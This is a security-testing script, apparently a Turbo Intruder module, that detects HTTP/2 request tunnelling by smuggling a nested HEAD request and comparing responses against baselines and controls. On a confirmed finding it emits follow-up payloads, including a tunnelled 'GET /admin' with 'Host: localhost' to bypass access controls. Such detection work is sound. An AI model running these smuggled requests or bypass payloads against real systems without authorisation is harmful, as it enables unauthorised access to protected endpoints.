// HTTP/2 request tunnelling (HTTP Request Smuggler H2-TUNNEL): target.req (no %s) has FOO BAR AAH where the tunnelled request goes, e.g. as the body after Content-Length: 0; it is replaced by a HEAD request (or base_input) and sent kettled 5 times over one connection; confirmed only when 3 answered baselines agree, the response carries the nested path's control status line twice and the baseline does not, and a no-prefix control stays clean; otherwise open with the reason. Prints one JSON verdict line with next and uses.
fn queue_requests(target, wordlists) {
    if !target.req.contains("FOO BAR AAH") { throw "smuggle-h2-tunnel: target.req needs the marker FOO BAR AAH"; }
    let engine = request_engine(#{ endpoint: target.endpoint, engine: "http2", concurrent_connections: 1, requests_per_connection: 100, max_retries_per_request: 0 });
    let nested = if target.base_input == "" { default_nested() } else { target.base_input };
    if !nested.contains("\r") { nested.replace("\n", "\r\n"); }
    let sent = 0;
    let base = ();
    let base_ok = 0;
    let base_agree = true;
    let odd = "";
    for i in 0..3 {
        let b = engine.send(target.req, (), #{ label: "baseline", kettled: true });
        sent += 1;
        if !is_answered(b) {
            if odd == "" { odd = "baseline request failed or answered " + b.status + " (" + b.error + ")"; }
        } else if base == () {
            base = b;
            base_ok = 1;
        } else {
            base_ok += 1;
            if !same_answer(base, b) { base_agree = false; }
        }
    }
    if base_ok < 3 || !base_agree {
        let why = if base_ok < 3 { "fewer than 3 answered baselines" } else { "the 3 baselines do not agree (changing page or rate limit)" };
        finish(engine, "open", why + (if odd != "" { "; " + odd } else { "" }), sent, 0, base_ok);
        return;
    }
    let control = engine.send(nested_head(nested), (), #{ label: "proof control", kettled: true });
    sent += 1;
    if !is_answered(control) {
        finish(engine, "open", "the direct request for the tunnelled path did not answer cleanly", sent, 0, base_ok);
        return;
    }
    let expected = "HTTP/1\\.[01] " + control.status + "( |\\r|$)";
    if regex_is_match(expected, http_body(base.response)) {
        finish(engine, "open", "the baseline page already quotes the expected status line (HTTP/1.x " + control.status + ")", sent, 0, base_ok);
        return;
    }
    for i in 0..2 {
        let c = engine.send(target.req, (), #{ label: "control", kettled: true });
        sent += 1;
        if !is_answered(c) || !same_answer(c, base) || regex_is_match(expected, http_body(c.response)) {
            odd = "the control with the same shape but without the prefix did not stay clean";
        }
    }
    if odd != "" {
        finish(engine, "open", odd, sent, 0, base_ok);
        return;
    }
    let attack = target.req;
    attack.replace("FOO BAR AAH", nested);
    let fix = target.req.sub_string(target.req.index_of("\r\n\r\n") + 4).contains("0\r\n\r\nFOO BAR AAH");
    let hits = 0;
    let noise = "";
    for i in 0..5 {
        let v = engine.send(attack, (), #{ label: "attack", kettled: true, fix_content_length: fix });
        sent += 1;
        if !is_answered(v) {
            if noise == "" { noise = "tunnel request failed or answered " + v.status + " (" + v.error + ")"; }
        } else if regex_is_match(expected, http_body(v.response)) {
            v.label = "smuggled";
            table.add(v);
            hits += 1;
        }
    }
    let verdict = if hits >= 2 {
        "confirmed"
    } else if noise != "" {
        "open"
    } else if hits == 1 {
        "open"
    } else {
        "not_shown"
    };
    let reason = if verdict == "confirmed" {
        "response body carried the nested path's full status line (HTTP/1.x " + control.status + ") " + hits + " times; baselines agree and the no-prefix control is clean"
    } else if noise != "" {
        noise
    } else if hits == 1 {
        "only one response carried the nested status line; it did not repeat twice"
    } else {
        "no response body carried the nested path's status line"
    };
    finish(engine, verdict, reason, sent, hits, base_ok);
}
fn handle_response(req, interesting) {}
fn is_answered(r) { r.status != 0 && r.error == () && r.status != 429 && r.status != 503 }
fn same_answer(a, b) {
    a.status == b.status
        && atk_mask(http_body(a.response)) == atk_mask(http_body(b.response))
        && atk_mask(atk_location(a.response)) == atk_mask(atk_location(b.response))
}
fn host() {
    let h = if target.endpoint.contains("://") { target.endpoint.split("://")[1] } else { "localhost" };
    let cut = -1;
    for ch in ["/", "?", "#"] {
        let i = h.index_of(ch);
        if i >= 0 && (cut < 0 || i < cut) { cut = i; }
    }
    if cut >= 0 { h = h.sub_string(0, cut); }
    h
}
fn nested_head(nested) {
    let sep = nested.index_of("\r\n\r\n");
    if sep >= 0 { nested.sub_string(0, sep + 4) } else { nested }
}
fn default_nested() {
    "HEAD /fjn404" + randstr(8, true) + " HTTP/1.1\r\nHost: " + host() + "\r\n\r\nX-NoResponseQueue-Poisoning"
}
fn next_call(example, request, prefix) {
    let o = #{ example: example, request: request, base_input: prefix };
    if target.endpoint != "" { o.endpoint = target.endpoint; }
    o
}
fn finish(engine, verdict, reason, sent, hits, baselines) {
    let h = host();
    let next = next_call("smuggle-h2-tunnel", target.req, default_nested());
    let uses = [];
    if verdict == "confirmed" {
        uses.push(#{ name: "bypass", intruder: next_call("smuggle-h2-tunnel", target.req, "GET /admin HTTP/1.1\r\nHost: localhost\r\n\r\nX-NoResponseQueue-Poisoning") });
        uses.push(#{ name: "reflect", intruder: next_call("smuggle-h2-tunnel", target.req, "POST /reflect HTTP/1.1\r\nHost: " + h + "\r\nContent-Length: 40\r\n\r\nX-NoResponseQueue-Poisoning") });
        uses.push(#{ name: "queue", intruder: next_call("smuggle-h2-tunnel", target.req, "HEAD /fjn404q" + randstr(8, true) + " HTTP/1.1\r\nHost: " + h + "\r\n\r\nX-NoResponseQueue-Poisoning") });
    }
    print(json_encode(#{
        verdict: verdict, class: "H2.TUNNEL", reason: reason, sent: sent, hits: hits,
        baselines: baselines, unsent: [],
        next: if verdict == "confirmed" { next } else { () },
        uses: uses
    }));
}
